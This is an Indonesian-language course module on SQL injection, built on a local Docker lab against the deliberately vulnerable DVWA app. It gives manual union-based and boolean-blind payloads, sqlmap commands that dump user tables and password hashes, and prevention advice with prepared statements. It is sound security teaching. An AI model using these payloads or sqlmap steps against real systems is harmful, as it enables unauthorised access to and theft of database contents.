# 💉 Pertemuan 9: Web Application Security — SQL Injection

## Daftar Isi
1. [Konsep SQL Injection](#1-konsep-sql-injection)
2. [Jenis-Jenis SQL Injection](#2-jenis-jenis-sql-injection)
3. [Setup Lab](#3-setup-lab)
4. [Lab A: Union-Based SQL Injection (Manual)](#4-lab-a-union-based-sql-injection-manual)
5. [Lab B: Otomatisasi dengan sqlmap](#5-lab-b-otomatisasi-dengan-sqlmap)
6. [Lab C: Blind SQL Injection](#6-lab-c-blind-sql-injection)
7. [Pencegahan](#7-pencegahan)
8. [Latihan Mandiri](#8-latihan-mandiri)
9. [Cleanup](#9-cleanup)

---

## 1. Konsep SQL Injection

**SQL Injection (SQLi)** terjadi ketika aplikasi memasukkan input pengguna langsung ke dalam query SQL tanpa pemisahan yang aman. Akibatnya, penyerang bisa mengubah arti query tersebut.

```sql
-- Query yang dibuat aplikasi:
SELECT first_name, last_name FROM users WHERE user_id = '<input>';

-- Input normal (1):
SELECT first_name, last_name FROM users WHERE user_id = '1';

-- Input penyerang (1' OR '1'='1):
SELECT first_name, last_name FROM users WHERE user_id = '1' OR '1'='1';
-- Kondisi OR '1'='1' selalu benar, sehingga SEMUA baris dikembalikan.
```

Dampaknya: penyerang bisa membaca data yang tidak seharusnya ia lihat, bahkan mengubah atau menghapus data.

---

## 2. Jenis-Jenis SQL Injection

| Jenis | Cara penyerang mendapat data | Contoh di lab ini |
| :---- | :--------------------------- | :---------------- |
| **In-band (Union-based)** | Hasil query ditampilkan langsung di halaman | Lab A |
| **Blind (Boolean-based)** | Tidak ada data di halaman; penyerang menebak lewat perbedaan respon "benar/salah" | Lab C |
| **Out-of-band** | Data dikirim lewat jalur lain (DNS/HTTP dari database) | Konsep saja |

---

## 3. Setup Lab

Lab ini memakai dua container dari `Labs/docker-compose-p9.yml`. Lab yang sama dipakai juga di Pertemuan 10 dan 11.

| Container | Peran | Alamat dari dalam network Docker |
| :-------- | :---- | :------------------------------- |
| `attacker-web` | Kali Linux, tempat kita menjalankan sqlmap | — |
| `dvwa-target` | DVWA (aplikasi web yang sengaja rentan) | `dvwa-target` |

Dari browser host, DVWA diakses di `http://localhost:8080`.

### Langkah 3.1 — Jalankan container

```bash
git clone https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank.git
cd Network-Security-Course-Bank/Labs
docker compose -f docker-compose-p9.yml up -d
docker compose -f docker-compose-p9.yml ps
```

Output `ps` harus menampilkan `attacker-web` dan `dvwa-target` dengan status `Up`.

### Langkah 3.2 — Buat database DVWA (sekali saja)

DVWA baru bisa dipakai setelah databasenya dibuat.

1. Buka `http://localhost:8080/setup.php`
2. Klik **Create / Reset Database**
3. Tunggu sampai muncul pesan bahwa database berhasil dibuat

![Halaman setup DVWA](Pertemuan9/screenshots/00-setup-dvwa.jpg)

### Langkah 3.3 — Login dan atur security level

1. Buka `http://localhost:8080/login.php`
2. Isi Username `admin` dan Password `password`, lalu klik **Login**
3. Klik **DVWA Security** di sidebar kiri
4. Pilih **Low** di dropdown, lalu klik **Submit**
5. Pastikan pojok kiri bawah bertuliskan `Security Level: low`

![Halaman login DVWA](Pertemuan9/screenshots/01-login-dvwa.jpg)

![Beranda DVWA setelah login](Pertemuan9/screenshots/02-dvwa-home-setelah-login.jpg)

Level **Low** dipakai di semua lab pertemuan ini. Level Medium dan High sengaja dibuat lebih sulit.

### Langkah 3.4 — Pasang tools di attacker-web (sekali saja)

```bash
docker compose -f docker-compose-p9.yml exec attacker-web bash
apt-get update && apt-get install -y sqlmap curl nmap nikto python3
exit
```

Instalasi memakan waktu sekitar 2–3 menit dan membutuhkan internet. Tools tetap ada selama container belum dihapus.

> **Troubleshooting setup**
> - **Login gagal terus** → ulangi Langkah 3.2. Database belum dibuat atau sudah ter-reset.
> - **`localhost:8080` tidak terbuka** → cek `docker compose -f docker-compose-p9.yml logs dvwa-target`. Tunggu sampai muncul baris Apache berjalan.
> - **Port 8080 sudah dipakai** → matikan lab lain dulu dengan `docker compose down` di folder lab tersebut.

---

## 4. Lab A: Union-Based SQL Injection (Manual)

Tujuan: memahami bagaimana query asli bisa diubah, langkah demi langkah, tanpa tool otomatis.

Buka menu **SQL Injection** di DVWA. Semua payload di bawah diketik di kolom **User ID**, lalu klik **Submit**.

> **Catatan:** `#` adalah tanda komentar SQL. Ia membuang sisa query asli. Di form, ketik apa adanya. Kalau ditaruh langsung di URL, tulis `%23`.

### Langkah 4.1 — Cek apakah input masuk ke query

| Input | Hasil yang diharapkan |
| :---- | :-------------------- |
| `1` | Muncul satu user (First name dan Surname) |
| `1'` | Muncul error SQL, misalnya `You have an error in your SQL syntax` |

Error pada `1'` membuktikan input Anda masuk langsung ke query tanpa dibersihkan.

![Input 1 menampilkan user admin](Pertemuan9/screenshots/03-lab-a-input-1-admin.jpg)

![Input 1' memunculkan error SQL](Pertemuan9/screenshots/04-lab-a-error-quote.jpg)

### Langkah 4.2 — Hitung jumlah kolom dengan ORDER BY

Coba satu per satu:

| Input | Hasil yang diharapkan |
| :---- | :-------------------- |
| `1' ORDER BY 1#` | Data tampil normal |
| `1' ORDER BY 2#` | Data tampil normal |
| `1' ORDER BY 3#` | Error `Unknown column '3' in 'order clause'` |

Kesimpulan: query asli memiliki **2 kolom**.

![ORDER BY 2 masih normal](Pertemuan9/screenshots/05-lab-a-order-by-2-ok.jpg)

![ORDER BY 3 menghasilkan error](Pertemuan9/screenshots/06-lab-a-order-by-3-error.jpg)

### Langkah 4.3 — Cari kolom yang tampil di layar

```sql
1' UNION SELECT 1,2#
```

Angka `1` dan `2` akan muncul di First name dan Surname. Kolom inilah yang bisa kita isi dengan data pilihan kita.

![UNION SELECT 1,2 menampilkan angka 1 dan 2](Pertemuan9/screenshots/07-lab-a-union-1-2.jpg)

> Jika hanya data user biasa yang muncul, pastikan security level sudah `low` dan tidak ada spasi yang hilang.

### Langkah 4.4 — Ambil nama database dan user

```sql
1' UNION SELECT database(), user()#
```

- First name → nama database (`dvwa`)
- Surname → user database yang dipakai aplikasi (dalam lab ini: `app@localhost`)

![Nama database dan user database](Pertemuan9/screenshots/08-lab-a-database-user.jpg)

### Langkah 4.5 — Ambil daftar tabel

```sql
1' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema='dvwa'#
```

Di antara hasilnya akan terlihat tabel `users` (dan `guestbook`).

![Daftar tabel di database dvwa](Pertemuan9/screenshots/09-lab-a-daftar-tabel.jpg)

### Langkah 4.6 — Ambil nama kolom tabel users

```sql
1' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users'#
```

Akan muncul kolom seperti `user` dan `password`.

### Langkah 4.7 — Ambil username dan hash password

```sql
1' UNION SELECT user, password FROM users#
```

Akan muncul username beserta hash MD5-nya. Contoh: hash `5f4dcc3b5aa765d61d8327deb882cf99` adalah hash dari kata `password`. Catat satu hash untuk dibahas di Pertemuan 2 (fungsi hash dan MD5).

![Username dan hash password](Pertemuan9/screenshots/10-lab-a-username-hash.jpg)

---

## 5. Lab B: Otomatisasi dengan sqlmap

`sqlmap` mengerjakan ulang langkah-langkah Lab A secara otomatis. Karena halaman DVWA butuh sesi login, kita kirim cookie dari browser.

### Langkah 5.1 — Ambil cookie dari browser

1. Di browser (sudah login, security Low), tekan `F12`
2. Buka tab **Application** (Chrome/Edge) atau **Storage** (Firefox)
3. Pilih **Cookies** → `http://localhost:8080`
4. Catat dua nilai:
   - `PHPSESSID` — string acak, berbeda untuk tiap sesi login
   - `security` — harus `low`

Di bagian berikut, ganti `PHPSESSID_ANDA` dengan nilai dari langkah ini.

### Langkah 5.2 — Masuk ke container attacker

```bash
docker compose -f docker-compose-p9.yml exec attacker-web bash
```

Prompt berubah menjadi `root@...`. Semua perintah sqlmap di bawah dijalankan di dalam sini. Target ditulis sebagai `dvwa-target`, bukan `localhost`, karena attacker dan DVWA berada di network Docker yang sama.

### Langkah 5.3 — Cek apakah parameter `id` rentan

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch
```

Di akhir output harus terlihat blok seperti ini (hasil nyata dari lab):

```
Parameter: id (GET)
    Type: boolean-based blind
    Type: error-based
    Type: time-based blind
    Type: UNION query
```

Artinya sqlmap menemukan parameter `id` yang rentan. Output lengkap bisa berbeda sedikit antar-mesin, yang penting baris `Parameter: id (GET)` muncul.

### Langkah 5.4 — Lihat versi database (banner)

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --banner
```

Pada lab ini hasilnya `back-end DBMS: MySQL >= 5.1 (MariaDB fork)` dan `banner: '10.1.26-MariaDB-...'`. Jadi database-nya sebenarnya MariaDB, yang kompatibel dengan MySQL.

### Langkah 5.5 — Lihat daftar database

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --dbs
```

Output `available databases` akan memuat `dvwa`.

### Langkah 5.6 — Dump tabel users

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch -D dvwa -T users --dump
```

Hasil juga disimpan sebagai CSV di dalam container:

```bash
cat /root/.local/share/sqlmap/output/dvwa-target/dump/dvwa/users.csv
```

> **Troubleshooting sqlmap**
> - **`target URL content is stable` / parameter tidak rentan** → pastikan `security=low` ada di cookie.
> - **`all tested parameters do not appear to be injectable`** → cookie sudah kedaluwarsa (misalnya setelah logout). Ulangi Langkah 5.1.
> - **sqlmap meminta konfirmasi** → tambahkan `--batch` agar memakai jawaban default.

---

## 6. Lab C: Blind SQL Injection

Pada halaman ini, aplikasi tidak menampilkan data hasil query. Yang ditampilkan hanya apakah User ID ada atau tidak.

### Langkah 6.1 — Amati perbedaan respon

Buka menu **SQL Injection (Blind)** di DVWA, lalu coba input berikut:

| Input | Respon yang muncul | Arti |
| :---- | :----------------- | :--- |
| `1` | `User ID exists in the database.` | Data ada |
| `1' AND 1=1#` | `User ID exists in the database.` | Kondisi **benar** |
| `1' AND 1=2#` | `User ID is MISSING from the database.` | Kondisi **salah** |

Penyerang tidak perlu melihat data. Ia cukup mengajukan pertanyaan benar/salah berulang kali. Teknik inilah yang disebut **Boolean-based blind**.

![User ID 1 ada di database](Pertemuan9/screenshots/11-lab-c-blind-1-exists.jpg)

![Kondisi AND 1=1 benar: exists](Pertemuan9/screenshots/12-lab-c-blind-and-1-1-exists.jpg)

![Kondisi AND 1=2 salah: MISSING](Pertemuan9/screenshots/13-lab-c-blind-and-1-2-missing.jpg)

### Langkah 6.2 — Biarkan sqlmap mengerjakannya

Dari dalam container `attacker-web`:

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli_blind/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --technique=B --dbs
```

`--technique=B` memaksa sqlmap hanya memakai teknik Boolean-based. Meski halaman tidak menampilkan data, nama database tetap bisa diambil satu karakter per satu.

> **Catatan:** Saat berjalan, sqlmap akan menampilkan peringatan `404 (Not Found)` puluhan hingga ratusan kali. Itu normal: DVWA mengembalikan status 404 untuk jawaban "MISSING", dan sqlmap memakai perbedaan jawaban itu untuk menebak data. Peringatan ini bukan error.

---

## 7. Pencegahan

| Cara | Keterangan |
| :--- | :--------- |
| **Prepared statement** (paling efektif) | Query dan data dikirim terpisah, sehingga input tidak pernah dianggap sebagai perintah SQL |
| **Validasi input** | Terima hanya format yang benar, misalnya ID harus angka |
| **Least privilege** | Akun database aplikasi tidak boleh punya hak seperti `DROP TABLE` atau akses `root` |
| **Pesan error generik** | Jangan tampilkan error SQL mentah ke pengguna |

Contoh prepared statement (PHP PDO):

```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE user_id = :id');
$stmt->execute(['id' => $_GET['id']]);
```

---

## 8. Latihan Mandiri

1. **Union-based tanpa panduan.** Ulangi Lab A dari awal tanpa melihat langkah. Tulis setiap payload dan hasilnya di laporan.
2. **Bandingkan manual vs sqlmap.** Jelaskan perbedaan jumlah langkah dan waktu yang dibutuhkan antara Lab A dan Lab B.
3. **Blind dengan sqlmap.** Jalankan Lab C sampai sqlmap menampilkan nama tabel di database `dvwa`. Jelaskan mengapa prosesnya lebih lama daripada Lab B.
4. **Bypass login di aplikasi lain.** Cari aplikasi latihan lain (bukan DVWA) dan coba login dengan `' OR '1'='1`. Jelaskan mengapa payload itu bisa berhasil.

> Latihan di atas hanya boleh dilakukan di lab lokal. Jangan menguji situs atau server milik orang lain.

---

## 9. Cleanup

Setelah selesai praktik:

```bash
cd Network-Security-Course-Bank/Labs
docker compose -f docker-compose-p9.yml down -v
```

`-v` juga menghapus volume, sehingga database DVWA ikut dihapus. Jalankan Langkah 3.2 lagi saat memulai ulang.

---

## 📚 Repository

GitHub: https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank

Lab compose: `Labs/docker-compose-p9.yml`
